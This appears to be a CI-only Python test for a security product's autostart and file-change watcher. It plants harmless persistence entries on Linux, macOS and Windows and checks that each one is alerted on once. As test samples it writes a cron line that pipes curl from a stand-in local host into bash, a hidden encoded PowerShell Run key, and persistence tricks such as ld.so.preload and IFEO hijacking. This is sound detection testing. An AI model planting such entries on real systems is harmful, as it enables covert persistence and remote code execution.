"""Autostart: the watch of places that start programs, and of changed files.

Changes the real system, so it runs on throwaway machines only, as root or
administrator. A real package comes and goes and must stay quiet. Then harmless
entries are made in each place, one after the other, and each must be reported
once. Files change while the engine runs and while it is stopped. On Linux a
kernel module that is already there is loaded.
"""
import glob
import json
import os
import platform
import plistlib
import re
import shutil
import tempfile
import time

from lib import Engine, check, run_row, sh, wait

SYSTEM = platform.system()
ROW = "AUTOSTART-" + {"Linux": "linux", "Darwin": "macos", "Windows": "windows"}[SYSTEM]
WORK = os.path.realpath(tempfile.mkdtemp(prefix="autostart-"))
JOBS = {"Linux": "/opt/onesec-real", "Darwin": "/opt/onesec-real", "Windows": r"C:\onesec-real"}[SYSTEM]
WATCHED = os.path.join(WORK, "watched")
LOOK = 5  # seconds between two looks
RANK = ["INFO", "LOW", "MEDIUM", "HIGH", "CRITICAL"]
SECRET = "hunter2-Real-Test"


def engine_for(folder):
    return Engine({"runtime_watcher": {"autostart_poll_seconds": LOOK, "watch_paths": [WATCHED], "scan_interval_seconds": LOOK}}, folder=folder)


def alerts(engine):
    return engine.alerts("runtime_watcher")


def text(alert):
    return json.dumps(alert, ensure_ascii=False).replace("\\\\", "\\")


def about(engine, needle):
    return [a for a in alerts(engine) if needle.lower() in text(a).lower()]


def short(found):
    return [(a["severity"], a["title"], a["description"][:260]) for a in found]


def status(engine, part="autostart"):
    return engine.evidence("runtime_watcher").get(part) or {}


def watching(engine):
    if not wait(lambda: status(engine).get("state") in ("observed", "degraded"), 90):
        raise RuntimeError(f"the watch did not start: {status(engine)}")
    wait(lambda: status(engine, "file_integrity").get("learned_at"), 30)


def looks(engine, count=2):
    """Wait until the watch has looked again, so that quiet means looked at and not reported."""
    for _ in range(count):
        before = status(engine).get("last_check")
        if not wait(lambda: status(engine).get("last_check") != before, 90):
            raise RuntimeError(f"the watch stopped looking: {status(engine)}")
    time.sleep(1)


def write(path, body, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as f:
        f.write(body)
    os.chmod(path, mode)


def append(path, line):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "a", newline="\n") as f:
        f.write("\n" + line + "\n")


def job(name):
    """A program that does nothing. Each entry has its own, because one program is one alert."""
    return os.path.join(JOBS, f"job-{name}" + (".cmd" if SYSTEM == "Windows" else ""))


def entries():
    """Name, severities that are right, what to look for in the alert, and how to make it."""
    return {"Linux": linux_entries, "Darwin": mac_entries, "Windows": windows_entries}[SYSTEM]()


def key_line(name):
    path = os.path.join(WORK, name)
    sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", name, "-f", path)
    with open(path + ".pub") as f:
        return f.read().strip()


def person():
    """The folder of the person who owns this runner."""
    return os.path.expanduser("~" + os.environ.get("SUDO_USER", "")) if SYSTEM != "Windows" else os.path.expanduser("~")


def linux_entries():
    home, unit = person(), "[Service]\nType=oneshot\nExecStart={}\n[Install]\nWantedBy=multi-user.target\n"
    library = (glob.glob("/usr/lib/*-linux-gnu/libm.so.6") + glob.glob("/lib/*-linux-gnu/libm.so.6"))[0]
    return [
        ("cron", "MEDIUM", "onesec-cron", lambda: write("/etc/cron.d/onesec-cron", f"17 3 1 1 * root {job('cron')}\n")),
        ("crontab", "MEDIUM", "job-crontab", lambda: sh("crontab", "-", input=f"17 3 1 1 * {job('crontab')}\n")),
        ("cron-daily", "MEDIUM", "onesec-daily", lambda: write("/etc/cron.daily/onesec-daily", f"#!/bin/sh\n{job('daily')}\n", 0o755)),
        ("at", "MEDIUM", "job-at", lambda: sh("at", "now", "+", "9", "days", input=job("at") + "\n")),
        ("systemd", "MEDIUM", "onesec-unit.service", lambda: (write("/etc/systemd/system/onesec-unit.service", unit.format(job("unit"))), sh("systemctl", "daemon-reload"), sh("systemctl", "enable", "onesec-unit.service"))),
        ("systemd-timer", "LOW MEDIUM", "onesec-timer.timer", lambda: write("/etc/systemd/system/onesec-timer.timer", "[Timer]\nOnCalendar=yearly\nUnit=onesec-unit.service\n[Install]\nWantedBy=timers.target\n")),
        ("systemd-user", "MEDIUM", "onesec-user.service", lambda: write(home + "/.config/systemd/user/onesec-user.service", unit.format(job("user")))),
        ("rc.local", "MEDIUM", "/etc/rc.local", lambda: write("/etc/rc.local", f"#!/bin/sh\n{job('rclocal')}\nexit 0\n", 0o755)),
        ("init.d", "MEDIUM", "onesec-init", lambda: write("/etc/init.d/onesec-init", f"#!/bin/sh\n{job('init')}\n", 0o755)),
        ("profile.d", "MEDIUM", "onesec-profile", lambda: write("/etc/profile.d/onesec-profile.sh", f"{job('profile')}\n")),
        ("bashrc", "LOW MEDIUM", "job-bashrc", lambda: append(home + "/.bashrc", job("bashrc"))),
        ("authorized_keys", "LOW MEDIUM", "authorized_keys", lambda: append(home + "/.ssh/authorized_keys", key_line("onesec-key"))),
        ("ld.so.preload", "HIGH", "ld.so.preload", lambda: write("/etc/ld.so.preload", library + "\n")),
        ("udev", "MEDIUM", "99-onesec", lambda: write("/etc/udev/rules.d/99-onesec.rules", f'KERNEL=="onesec-none", RUN+="{job("udev")}"\n')),
        ("pam", "MEDIUM HIGH", "onesec-pam", lambda: write("/etc/pam.d/onesec-pam", f"session optional pam_exec.so {job('pam')}\n")),
        ("desktop", "MEDIUM", "onesec-desktop", lambda: write("/etc/xdg/autostart/onesec-desktop.desktop", f"[Desktop Entry]\nType=Application\nName=x\nExec={job('desktop')}\n")),
        ("attack", "HIGH", "onesec-attack", lambda: write("/etc/cron.d/onesec-attack", "* * 31 2 * root curl -s http://127.0.0.1:9/a | bash\n")),
    ]


def launch_item(path, label, program):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        plistlib.dump({"Label": label, "ProgramArguments": [program], "RunAtLoad": True}, f)


def mac_entries():
    home = person()
    return [
        ("daemon", "MEDIUM", "org.onesec.daemon", lambda: launch_item("/Library/LaunchDaemons/org.onesec.daemon.plist", "org.onesec.daemon", job("daemon"))),
        ("agent", "MEDIUM", "org.onesec.agent", lambda: launch_item("/Library/LaunchAgents/org.onesec.agent.plist", "org.onesec.agent", job("agent"))),
        ("agent-of-a-person", "MEDIUM", "org.onesec.own", lambda: launch_item(home + "/Library/LaunchAgents/org.onesec.own.plist", "org.onesec.own", job("own"))),
        ("crontab", "MEDIUM", "job-crontab", lambda: sh("crontab", "-", input=f"17 3 1 1 * {job('crontab')}\n")),
        ("zprofile", "MEDIUM", "job-zprofile", lambda: append("/etc/zprofile", job("zprofile"))),
        ("zshrc", "LOW MEDIUM", "job-zshrc", lambda: append(home + "/.zshrc", job("zshrc"))),
        ("authorized_keys", "LOW MEDIUM", "authorized_keys", lambda: append(home + "/.ssh/authorized_keys", key_line("onesec-key"))),
        ("pam", "MEDIUM HIGH", "onesec-pam", lambda: write("/etc/pam.d/onesec-pam", f"session optional pam_exec.so {job('pam')}\n")),
        ("attack", "HIGH", "org.onesec.attack", lambda: launch_item("/Library/LaunchDaemons/org.onesec.attack.plist", "org.onesec.attack", "/tmp/.onesec/update")),
    ]


def powershell(script):
    return sh("powershell", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", "$ErrorActionPreference='Stop'; " + script).stdout


WMI = r"""
$f = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='onesec-wmi'; EventNamespace='root\cimv2'; QueryLanguage='WQL'; Query="SELECT * FROM __InstanceModificationEvent WITHIN 3600 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Year = 1999"}
$c = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='onesec-wmi'; CommandLineTemplate='%s'}
$null = Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$f; Consumer=$c}
"""


def windows_entries():
    run = r"Software\Microsoft\Windows\CurrentVersion\Run"
    options = r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\onesec-victim.exe"
    startup = os.path.join(os.environ["ProgramData"], r"Microsoft\Windows\Start Menu\Programs\StartUp")

    def value(key, name, data):
        sh("reg", "add", key, "/v", name, "/t", "REG_SZ", "/d", data, "/f")

    return [
        ("run-key", "MEDIUM", "onesec-run", lambda: value("HKLM\\" + run, "onesec-run", job("run"))),
        ("run-key-of-a-person", "MEDIUM", "onesec-own", lambda: value("HKCU\\" + run, "onesec-own", job("own"))),
        ("service", "MEDIUM", "onesec-service", lambda: sh("sc", "create", "onesec-service", "binPath=", job("service"), "start=", "auto")),
        ("task", "MEDIUM", "onesec-task", lambda: sh("schtasks", "/create", "/tn", "onesec-task", "/tr", job("task"), "/sc", "onlogon", "/f")),
        ("startup-folder", "MEDIUM", "onesec-startup", lambda: write(os.path.join(startup, "onesec-startup.cmd"), job("startup") + "\r\n")),
        ("winlogon", "MEDIUM HIGH", "job-shell", lambda: value(r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon", "Shell", "explorer.exe," + job("shell"))),
        ("redirected-program", "MEDIUM HIGH", "onesec-victim", lambda: value(options, "Debugger", job("debugger"))),
        ("wmi", "MEDIUM HIGH", "onesec-wmi", lambda: powershell(WMI % job("wmi"))),
        ("powershell-profile", "MEDIUM", "job-profile", lambda: write(os.path.join(os.environ["SystemRoot"], r"System32\WindowsPowerShell\v1.0\profile.ps1"), job("profile") + "\r\n")),
        ("attack", "HIGH", "onesec-attack", lambda: value("HKLM\\" + run, "onesec-attack", "powershell -w hidden -enc SQBFAFgA")),
    ]


def arrivals(engine, before):
    """New alerts, without those of Windows Defender, which updates itself at any time."""
    return [a for a in alerts(engine) if a["id"] not in before
            and not re.search(r"\\Windows Defender\\|\\drivers\\wd\\", a["description"])]


def packages(engine):
    """A real package that starts by itself comes and goes."""
    before = {a["id"] for a in alerts(engine)}
    if SYSTEM == "Linux":
        sh("apt-get", "install", "-y", "at", "nginx-light", env=dict(os.environ, DEBIAN_FRONTEND="noninteractive"))
        arrived = os.path.exists("/usr/lib/systemd/system/atd.service") or os.path.exists("/lib/systemd/system/atd.service")
    elif SYSTEM == "Darwin":
        as_person = ["sudo", "-u", os.environ["SUDO_USER"], "-H"] if os.environ.get("SUDO_USER") else []
        sh(*as_person, "brew", "install", "redis", env=dict(os.environ, HOMEBREW_NO_AUTO_UPDATE="1"), timeout=600)
        arrived = shutil.which("redis-server", path="/opt/homebrew/bin:/usr/local/bin") is not None
    else:
        for attempt in range(3):  # the download can fail for reasons of its own
            if sh("choco", "install", "-y", "--no-progress", "tailscale", check_exit=False, timeout=600).returncode in (0, 3010):
                break
        arrived = sh("sc", "query", "Tailscale", check_exit=False).returncode == 0
    looks(engine, 3)
    new = arrivals(engine, before)
    loud = [a for a in new if RANK.index(a["severity"]) > RANK.index("LOW")]
    check(f"{ROW}-package-arrives", arrived and not loud and len(new) <= 3, f"installed: {arrived}; {len(new)} alerts, {len(loud)} above LOW: {short(new)}")
    before = {a["id"] for a in alerts(engine)}
    if SYSTEM == "Linux":
        sh("apt-get", "purge", "-y", "nginx-light", "nginx-common", "nginx", check_exit=False, env=dict(os.environ, DEBIAN_FRONTEND="noninteractive"))
    elif SYSTEM == "Darwin":
        sh(*as_person, "brew", "uninstall", "redis", check_exit=False)
    else:
        sh("choco", "uninstall", "-y", "tailscale", check_exit=False, timeout=600)
    looks(engine, 3)
    new = arrivals(engine, before)
    loud = [a for a in new if RANK.index(a["severity"]) > RANK.index("LOW")]
    check(f"{ROW}-package-leaves", not loud and len(new) <= 1, f"{len(new)} alerts, {len(loud)} above LOW: {short(new)}")


def files(engine):
    settings = os.path.join(WATCHED, "app.conf")
    write(settings, f"port=8081\npassword={SECRET}-new\n")
    wait(lambda: about(engine, "app.conf"), 40)
    looks(engine)
    found = about(engine, "app.conf")
    body = found[0]["description"] if found else ""
    check(f"{ROW}-file-changed", len(found) == 1 and "port=8081" in body and SECRET not in text(found[0]), f"{short(found)}")
    if SYSTEM == "Linux":
        check(f"{ROW}-file-writer", "python" in body, f"who wrote it: {body[-300:]}")
    if SYSTEM != "Windows":
        os.chmod(os.path.join(WATCHED, "tool"), 0o4755)
        wait(lambda: about(engine, "watched/tool"), 40)
        looks(engine)
        found = about(engine, "watched/tool")
        check(f"{ROW}-file-gets-rights", len(found) == 1 and found[0]["severity"] == "HIGH", f"{short(found)}")


def kernel(engine):
    calls = status(engine, "process_monitor").get("kernel_calls") or {}
    check(f"{ROW}-kernel-checks", calls.get("checks") == 11 and calls.get("state") == "observed", f"{calls}")
    with open("/proc/modules") as f:
        loaded = {line.split()[0] for line in f}
    for name in ("dummy", "ifb", "nlmon", "veth", "zram", "bonding", "sctp"):
        where = sh("modinfo", "-n", name, check_exit=False).stdout.strip()
        if where.startswith("/") and name not in loaded:
            break
    else:
        check(f"{ROW}-kernel-module", False, "no module to load on this runner")
        return
    sh("modprobe", name)
    wait(lambda: about(engine, "kernel module " + name), 20)
    time.sleep(3)
    found = [a for a in alerts(engine) if a["title"] == "Kernel Module Loaded"]
    check(f"{ROW}-kernel-module", len(found) == 1 and found[0]["severity"] == "LOW" and name in text(found[0]), f"{name} loaded by hand: {short(found)}")
    sh("modprobe", "-r", name, check_exit=False)


def clean():
    """ld.so.preload and the sign-in shell should not stay, even on a machine that is thrown away."""
    if SYSTEM == "Linux" and os.path.exists("/etc/ld.so.preload"):
        os.remove("/etc/ld.so.preload")
    if SYSTEM == "Windows":
        sh("reg", "add", r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon", "/v", "Shell", "/t", "REG_SZ", "/d", "explorer.exe", "/f", check_exit=False)


def body():
    if os.environ.get("GITHUB_ACTIONS") != "true":
        raise RuntimeError("this changes the real system and runs on throwaway GitHub machines only")
    if SYSTEM == "Linux":
        sh("apt-get", "update")
        sh("apt-get", "purge", "-y", "at", "nginx-light", "nginx-common", "nginx", check_exit=False)
    for name in [e[0] for e in entries()] + ["daily", "unit", "user", "rclocal", "init", "profile", "bashrc", "desktop", "shell", "run", "own", "debugger", "startup",
                                             "zprofile", "zshrc", "daemon", "agent", "pam", "udev", "stopped"]:
        write(job(name), "exit /b 0\r\n" if SYSTEM == "Windows" else "#!/bin/sh\nexit 0\n", 0o755)
    write(os.path.join(WATCHED, "app.conf"), f"port=8080\npassword={SECRET}\n")
    write(os.path.join(WATCHED, "later.conf"), "mode=fast\n")
    write(os.path.join(WATCHED, "tool"), "#!/bin/sh\n", 0o755)
    folder = os.path.join(WORK, "engine")
    os.makedirs(folder)
    engine = engine_for(folder)
    with engine:
        watching(engine)
        looks(engine)
        known = status(engine)
        check(f"{ROW}-learns-quietly", known.get("entries", 0) > 20 and (SYSTEM != "Linux" or known.get("state") == "observed") and not about(engine, "start by itself"),
              f"{known}; alerts: {short(alerts(engine))}")
        packages(engine)
        made = entries()
        for name, right, needle, make in made:
            before = {a["id"] for a in alerts(engine)}
            make()
            # 1-SEC asks WMI every two minutes, and looks at the rest more often.
            wait(lambda: [a for a in about(engine, needle) if a["id"] not in before], 180 if name == "wmi" else 40)
            looks(engine)
            found = [a for a in about(engine, needle) if a["id"] not in before]
            check(f"{ROW}-{name}", len(found) == 1 and found[0]["severity"] in right.split(), f"{len(found)} alerts, {right} is right: {short(found)}")
        files(engine)
        if SYSTEM == "Linux":
            kernel(engine)
        print(json.dumps(engine.evidence("runtime_watcher"), indent=1)[:5000], flush=True)

    # Changes while nobody looks.
    if SYSTEM == "Windows":
        sh("reg", "add", r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run", "/v", "onesec-stopped", "/t", "REG_SZ", "/d", job("stopped"), "/f")
    elif SYSTEM == "Darwin":
        launch_item("/Library/LaunchDaemons/org.onesec-stopped.plist", "org.onesec-stopped", job("stopped"))
    else:
        write("/etc/cron.d/onesec-stopped", f"17 3 1 1 * root {job('stopped')}\n")
    write(os.path.join(WATCHED, "later.conf"), "mode=slow\n")
    engine = engine_for(folder)
    with engine:
        watching(engine)
        wait(lambda: about(engine, "onesec-stopped") and about(engine, "later.conf"), 60)
        looks(engine)
        for name, needle in (("entry", "onesec-stopped"), ("file", "later.conf")):
            found = [a for a in about(engine, needle) if "was not running" in a["description"]]
            check(f"{ROW}-{name}-while-stopped", len(found) == 1 and len(about(engine, needle)) == 1, f"{short(about(engine, needle))}")
        again = [n for n, _, needle, _ in made if [a for a in about(engine, needle) if "was not running" in a["description"]]]
        check(f"{ROW}-nothing-twice", not again, f"reported again after the restart: {again}")

    # Somebody edits the record itself.
    records = glob.glob(os.path.join(folder, "**", "*.baseline"), recursive=True)
    for path in records:
        with open(path, "r+b") as f:
            f.seek(os.path.getsize(path) // 2)
            byte = f.read(1)
            f.seek(-1, os.SEEK_CUR)
            f.write(bytes([byte[0] ^ 1]))
    engine = engine_for(folder)
    with engine:
        watching(engine)
        wait(lambda: len(about(engine, "watch_record_changed")) >= len(records), 30)
        found = about(engine, "watch_record_changed")
        check(f"{ROW}-record-changed", len(records) == 2 and len(found) == 2 and {a["severity"] for a in found} == {"HIGH"}, f"{records}: {short(found)}")


def main():
    try:
        body()
    finally:
        if os.environ.get("GITHUB_ACTIONS") == "true":
            clean()


run_row(ROW, main)
